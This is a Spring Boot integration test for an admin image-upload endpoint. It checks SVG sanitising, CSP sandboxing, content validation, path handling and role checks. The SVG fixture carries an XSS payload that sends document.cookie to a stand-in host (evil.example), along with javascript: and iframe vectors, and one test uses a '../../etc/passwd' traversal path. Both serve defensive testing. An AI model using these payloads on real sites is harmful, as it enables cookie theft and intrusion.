package com.example.kufim;

import com.example.kufim.admin.entity.AdminAccount;
import com.example.kufim.admin.entity.AdminRole;
import com.example.kufim.admin.repository.AdminAccountRepository;
import java.io.ByteArrayOutputStream;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.util.List;
import java.util.zip.CRC32;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.TestInstance;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.boot.test.web.server.LocalServerPort;
import org.springframework.security.crypto.password.PasswordEncoder;
import org.springframework.test.context.ActiveProfiles;
import tools.jackson.databind.JsonNode;
import tools.jackson.databind.ObjectMapper;

import static org.assertj.core.api.Assertions.assertThat;

/**
 * 학교 로고·축제 로고·대표 이미지 업로드.
 *
 * <p>SVG를 받는 것이 위험한 지점입니다. 브라우저는 SVG 안의 스크립트를 실행하고, 그 스크립트는
 * 이미지를 내보내는 출처의 쿠키를 읽을 수 있습니다. 그래서 두 겹으로 막습니다. 저장할 때
 * 걸러내고, 내보낼 때 샌드박스를 붙입니다. 한쪽만 확인하면 다른 쪽이 조용히 빠져도 모릅니다.
 *
 * <p>크기는 헤더에서 직접 읽습니다. 확장자와 Content-Type은 올리는 쪽이 정하는 값입니다.
 */
@SpringBootTest(webEnvironment = SpringBootTest.WebEnvironment.RANDOM_PORT)
@ActiveProfiles("test")
@TestInstance(TestInstance.Lifecycle.PER_CLASS)
class ImageUploadIntegrationTest {
    @LocalServerPort int port;
    @Autowired AdminAccountRepository accounts;
    @Autowired PasswordEncoder encoder;
    @Autowired ObjectMapper json;

    private final HttpClient client = HttpClient.newHttpClient();

    record Session(List<String> cookies, String csrf) {}

    @BeforeAll
    void fixture() {
        account("image-super", AdminRole.SUPER_ADMIN);
        account("image-booth", AdminRole.BOOTH_ADMIN);
    }

    @Test
    void pngKeepsItsBytesAndTheReturnedUrlIsRelative() throws Exception {
        var admin = login("image-super");
        byte[] png = png(320, 200);
        var stored = data(upload(png, "logo.png", "image/png", admin), 201);

        // 크기는 파일 이름이 아니라 헤더에서 읽습니다.
        assertThat(stored.path("width").asInt()).isEqualTo(320);
        assertThat(stored.path("height").asInt()).isEqualTo(200);
        // 배포 주소가 바뀌어도 저장된 값이 깨지지 않도록 서버 주소를 적지 않습니다.
        String imageUrl = stored.path("imageUrl").asString();
        assertThat(imageUrl).startsWith("/api/v1/images/").endsWith(".png");

        var served = bytes(imageUrl);
        assertThat(served.statusCode()).isEqualTo(200);
        assertThat(served.headers().firstValue("Content-Type").orElse("")).isEqualTo("image/png");
        // 다시 인코딩하지 않습니다. 로고의 투명 배경이 사라지면 안 됩니다.
        assertThat(served.body()).isEqualTo(png);
        assertThat(served.headers().firstValue("X-Content-Type-Options").orElse("")).isEqualTo("nosniff");
    }

    @Test
    void svgIsStrippedWhenStoredAndSandboxedWhenServed() throws Exception {
        var admin = login("image-super");
        String dangerous = """
                <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 50" width="100" height="50">
                  <script>fetch('https://evil.example/' + document.cookie)</script>
                  <a xlink:href="javascript&#58;alert(1)"><rect width="10" height="10" onclick="alert(1)"/></a>
                  <image href="https://evil.example/track.png"/>
                  <foreignObject><iframe src="https://evil.example"></iframe></foreignObject>
                </svg>""";
        var stored = data(upload(dangerous.getBytes(StandardCharsets.UTF_8), "logo.svg", "image/svg+xml", admin), 201);
        assertThat(stored.path("width").asInt()).isEqualTo(100);
        assertThat(stored.path("height").asInt()).isEqualTo(50);

        var served = bytes(stored.path("imageUrl").asString());
        assertThat(served.statusCode()).isEqualTo(200);
        String svg = new String(served.body(), StandardCharsets.UTF_8);
        assertThat(svg)
                .doesNotContain("<script", "onclick", "javascript", "foreignObject", "iframe", "evil.example");
        // 그림 자체는 남아야 합니다. 걸러내기가 파일을 비워 버리면 로고가 안 보입니다.
        assertThat(svg).contains("<svg", "rect");

        // 두 번째 겹. 걸러내기를 빠져나간 스크립트가 있어도 이 응답은 서비스와 같은 출처가 아닙니다.
        assertThat(served.headers().firstValue("Content-Type").orElse("")).isEqualTo("image/svg+xml");
        assertThat(served.headers().firstValue("Content-Security-Policy").orElse("")).contains("sandbox");
        assertThat(served.headers().firstValue("X-Content-Type-Options").orElse("")).isEqualTo("nosniff");
    }

    @Test
    void nonImagesAndWrongPathsAreRefused() throws Exception {
        var admin = login("image-super");
        // 이름이 png여도 내용이 이미지가 아니면 거절합니다.
        assertThat(error(upload("MZ\u0090 그냥 실행 파일".getBytes(StandardCharsets.UTF_8), "logo.png", "image/png", admin), 400))
                .isEqualTo("I001");
        assertThat(error(upload(new byte[0], "empty.png", "image/png", admin), 400)).isEqualTo("I001");

        // 주소에 들어온 키는 서버가 만든 모양이어야 합니다.
        // 경로 탈출은 톰캣이 400으로 먼저 끊고, 통과해도 컨트롤러의 정규식에서 404가 됩니다.
        assertThat(bytes("/api/v1/images/2026/../../etc/passwd").statusCode()).isIn(400, 404);
        assertThat(bytes("/api/v1/images/20x6/0123456789abcdef0123456789abcdef.png").statusCode()).isEqualTo(404);
        assertThat(bytes("/api/v1/images/2026/0123456789abcdef0123456789abcdef.png").statusCode()).isEqualTo(404);
    }

    @Test
    void boothAdminMayNotUploadAndAnonymousNeedsASession() throws Exception {
        // 부스 담당자는 로고나 도면을 올릴 일이 없습니다. 저장 공간을 쓰는 기능은 범위를 좁혀 둡니다.
        assertThat(error(upload(png(10, 10), "logo.png", "image/png", login("image-booth")), 403)).isEqualTo("A003");
        // 세션이 없는 쓰기는 CSRF 단계에서 막힙니다.
        assertThat(upload(png(10, 10), "logo.png", "image/png", null).statusCode()).isEqualTo(403);
    }

    // ---------------------------------------------------------------- 도우미

    /** 헤더만 올바른 최소 PNG. 크기를 헤더에서 읽는지 보기 위한 것이라 화소는 필요하지 않습니다. */
    private static byte[] png(int width, int height) throws Exception {
        var out = new ByteArrayOutputStream();
        out.write(new byte[] {(byte) 0x89, 'P', 'N', 'G', 0x0D, 0x0A, 0x1A, 0x0A});
        var ihdr = new ByteArrayOutputStream();
        ihdr.write("IHDR".getBytes(StandardCharsets.US_ASCII));
        ihdr.write(int32(width));
        ihdr.write(int32(height));
        ihdr.write(new byte[] {8, 6, 0, 0, 0});
        byte[] chunk = ihdr.toByteArray();
        out.write(int32(chunk.length - 4));
        out.write(chunk);
        var crc = new CRC32();
        crc.update(chunk);
        out.write(int32((int) crc.getValue()));
        out.write(int32(0));
        out.write("IEND".getBytes(StandardCharsets.US_ASCII));
        var endCrc = new CRC32();
        endCrc.update("IEND".getBytes(StandardCharsets.US_ASCII));
        out.write(int32((int) endCrc.getValue()));
        return out.toByteArray();
    }

    private static byte[] int32(int value) {
        return new byte[] {(byte) (value >>> 24), (byte) (value >>> 16), (byte) (value >>> 8), (byte) value};
    }

    private AdminAccount account(String loginId, AdminRole role) {
        return accounts.saveAndFlush(AdminAccount.builder().loginId(loginId)
                .passwordHash(encoder.encode("image-password-1")).name(loginId).role(role).build());
    }

    private Session login(String loginId) throws Exception {
        var res = client.send(HttpRequest.newBuilder(URI.create(url("/api/v1/admin/auth/login")))
                .header("Content-Type", "application/json")
                .POST(HttpRequest.BodyPublishers.ofString(
                        "{\"loginId\":\"%s\",\"password\":\"image-password-1\"}".formatted(loginId))).build(),
                HttpResponse.BodyHandlers.ofString());
        assertThat(res.statusCode()).as(res.body()).isEqualTo(200);
        var cookies = res.headers().allValues("Set-Cookie").stream().map(c -> c.split(";", 2)[0]).toList();
        var csrf = cookies.stream().filter(c -> c.startsWith("XSRF-TOKEN=")).map(c -> c.substring(11))
                .findFirst().orElseThrow();
        return new Session(cookies, csrf);
    }

    private HttpResponse<String> upload(byte[] content, String filename, String contentType, Session session)
            throws Exception {
        String boundary = "----kufim-image-boundary";
        var body = new ByteArrayOutputStream();
        body.write(("--" + boundary + "\r\nContent-Disposition: form-data; name=\"file\"; filename=\"" + filename
                + "\"\r\nContent-Type: " + contentType + "\r\n\r\n").getBytes(StandardCharsets.UTF_8));
        body.write(content);
        body.write(("\r\n--" + boundary + "--\r\n").getBytes(StandardCharsets.UTF_8));
        var b = HttpRequest.newBuilder(URI.create(url("/api/v1/admin/images")))
                .header("Content-Type", "multipart/form-data; boundary=" + boundary)
                .POST(HttpRequest.BodyPublishers.ofByteArray(body.toByteArray()));
        if (session != null)
            b.header("Cookie", String.join("; ", session.cookies())).header("X-XSRF-TOKEN", session.csrf());
        return client.send(b.build(), HttpResponse.BodyHandlers.ofString());
    }

    private HttpResponse<byte[]> bytes(String path) throws Exception {
        return client.send(HttpRequest.newBuilder(URI.create(url(path))).GET().build(),
                HttpResponse.BodyHandlers.ofByteArray());
    }

    private JsonNode data(HttpResponse<String> res, int status) {
        assertThat(res.statusCode()).as(res.body()).isEqualTo(status);
        return json.readTree(res.body()).path("data");
    }

    private String error(HttpResponse<String> res, int status) {
        assertThat(res.statusCode()).as(res.body()).isEqualTo(status);
        return json.readTree(res.body()).path("error").path("code").asString();
    }

    private String url(String path) { return "http://localhost:" + port + path; }
}
